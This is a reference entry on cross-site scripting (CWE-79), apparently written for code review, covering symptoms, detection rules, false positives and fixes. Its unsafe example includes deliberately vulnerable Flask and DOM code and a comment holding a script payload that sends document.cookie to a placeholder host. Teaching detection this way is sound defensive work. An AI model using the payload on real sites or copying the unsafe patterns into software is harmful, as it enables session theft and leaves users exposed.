# CWE-79: Cross-site Scripting (XSS)

**Category:** Injection
**Typical severity:** High
**Related:** CWE-80, CWE-83, CWE-116, OWASP A03:2021 Injection
**Keywords:** innerHTML, outerHTML, document.write, insertAdjacentHTML, dangerouslySetInnerHTML, v-html, eval, jQuery .html(), $(), Markup(), |safe, {% autoescape off %}, render_template_string, echo $_GET, Response(html)

## CWE-79 · Definition
User input is written into an HTML/JS context without escaping. The attacker's script runs in the victim's browser: session theft, actions performed on the victim's behalf.

Types: **Reflected** (from the request straight into the response), **Stored** (saved to the database and shown later), **DOM-based** (entirely in client-side JS).

## CWE-79 · Symptoms
- **Server:** `return "<p>" + request.args["q"] + "</p>"`, PHP `echo $_GET['x']`, Jinja `{{ x|safe }}`, `Markup(input)`, `render_template_string(input)` (also SSTI → CWE-1336)
- **Client:** `el.innerHTML = location.hash`, `document.write(...)`, React `dangerouslySetInnerHTML`, Vue `v-html`
- User-controlled URLs that may become `href="javascript:..."`

## CWE-79 · Unsafe example
```python
@app.route("/search")
def search():
    q = request.args.get("q", "")
    return f"<h1>Results: {q}</h1>"        # q = <script>fetch('//x/'+document.cookie)</script>
```

```javascript
const name = new URLSearchParams(location.search).get("name");
document.getElementById("greeting").innerHTML = "Hello " + name;
```

## CWE-79 · Safe example
```python
from markupsafe import escape
return f"<h1>Results: {escape(q)}</h1>"
# or: render_template("search.html", q=q)  → Jinja escapes automatically
```

```javascript
document.getElementById("greeting").textContent = "Hello " + name;
```

## CWE-79 · Detection rule
1. Source: request parameter, URL (`location.*`), `postMessage`, user content from the database.
2. Sink: a response that produces HTML, or an API that writes HTML into the DOM.
3. Is there escaping **appropriate to the output context**? (HTML body, attribute, JS string and URL need different escaping.)
4. Has auto-escaping been deliberately turned off (`|safe`, `Markup`, `dangerouslySetInnerHTML`)?
5. No escaping → CWE-79.

## CWE-79 · False positives
- The template engine auto-escapes and the value is printed with `{{ x }}` → safe.
- `textContent`, `innerText`, `setAttribute("data-x", ...)` → not interpreted as HTML.
- The content passes through a sanitizer such as DOMPurify.

## CWE-79 · Zero-day hint
Even in a new UI framework, look for user data flowing into an API whose name contains "raw HTML" (raw/unsafe/trusted/html). Also, values written into an attribute without quotes (`<img src=` + x + `>`) can break out even when escaped.

## CWE-79 · Remediation
- Escape according to the context; do not turn off the template engine's auto-escaping.
- Use `textContent` in the DOM; if HTML is needed, sanitize it with DOMPurify.
- Reduce impact with a Content-Security-Policy header and `HttpOnly` cookies.
